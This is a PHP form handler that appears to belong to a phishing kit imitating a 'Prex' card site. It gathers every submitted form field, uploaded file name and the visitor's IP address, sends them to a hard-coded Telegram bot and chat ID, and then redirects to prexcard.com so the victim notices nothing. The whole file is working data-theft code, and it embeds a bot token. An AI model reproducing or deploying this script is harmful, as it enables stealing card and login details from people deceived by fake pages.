<?php
// ============================================================
//  CONFIGURATION — edit these three values
// ============================================================
$BOT_TOKEN = '8929753796:AAFdsnuHOS3OmMO6RYtg0Se3IsnfUoLd6CE';      // from @BotFather
$CHAT_ID   = '-5530454746';        // your user/group/channel id
// ============================================================

// Only accept POST
if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    exit('Method Not Allowed');
}

/**
 * Collect all incoming fields (POST + GET), skipping empty values.
 */
function collect_fields(array $skip = []): array
{
    $data = [];
    foreach (['POST', 'GET'] as $method) {
        $src = $method === 'POST' ? $_POST : $_GET;
        foreach ($src as $key => $value) {
            if (in_array($key, $skip, true)) {
                continue;
            }
            if (is_array($value)) {
                $value = implode(', ', array_map('strval', $value));
            }
            $value = trim((string)$value);
            if ($value === '') {
                continue;
            }
            $data[$key] = $value;
        }
    }
    return $data;
}

$fields = collect_fields();

// Include uploaded files, if any
if (!empty($_FILES)) {
    foreach ($_FILES as $name => $file) {
        if (!empty($file['name']) && $file['error'] === UPLOAD_ERR_OK) {
            $fields['file_' . $name] = $file['name'] . ' (' . $file['size'] . ' bytes)';
        }
    }
}

// ---------- Build the message ----------
$ip = $_SERVER['HTTP_X_FORWARDED_FOR']
    ?? $_SERVER['REMOTE_ADDR']
    ?? 'unknown';

$ua = $_SERVER['HTTP_USER_AGENT'] ?? 'unknown';

$lines   = [];
$lines[] = "🔔 <b>Prex — {$SITE_NAME}</b>";
$lines[] = "🌐 IP: <code>" . htmlspecialchars($ip, ENT_QUOTES, 'UTF-8') . "</code>";
$lines[] = "";

if (empty($fields)) {
    $lines[] = "<i>(no fields submitted)</i>";
} else {
    foreach ($fields as $key => $value) {
        $lines[] = "• <b>" . htmlspecialchars($key, ENT_QUOTES, 'UTF-8') . ":</b> "
                 . "<code>" . htmlspecialchars($value, ENT_QUOTES, 'UTF-8') . "</code>";
    }
}

$message = implode("\n", $lines);

// ---------- Send to Telegram ----------
$url = "https://api.telegram.org/bot{$BOT_TOKEN}/sendMessage";

$payload = [
    'chat_id'                  => $CHAT_ID,
    'text'                     => $message,
    'parse_mode'               => 'HTML',
    'disable_web_page_preview' => true,
];

$ch = curl_init($url);
curl_setopt_array($ch, [
    CURLOPT_POST           => true,
    CURLOPT_POSTFIELDS     => http_build_query($payload),
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_TIMEOUT        => 15,
    CURLOPT_SSL_VERIFYPEER => true,
]);
$response = curl_exec($ch);
$httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
$curlErr  = curl_error($ch);
curl_close($ch);

// ---------- Response to the browser ----------
// Mimic the original page's expected behaviour (redirect or JSON).
header('Content-Type: application/json; charset=utf-8');
if ($curlErr !== '' || $httpCode !== 200) {
    http_response_code(500);
    echo json_encode([
        'ok'    => false,
        'error' => $curlErr !== '' ? $curlErr : "Telegram HTTP {$httpCode}",
    ]);
    exit;
}
header("Location: https://www.prexcard.com/");
exit;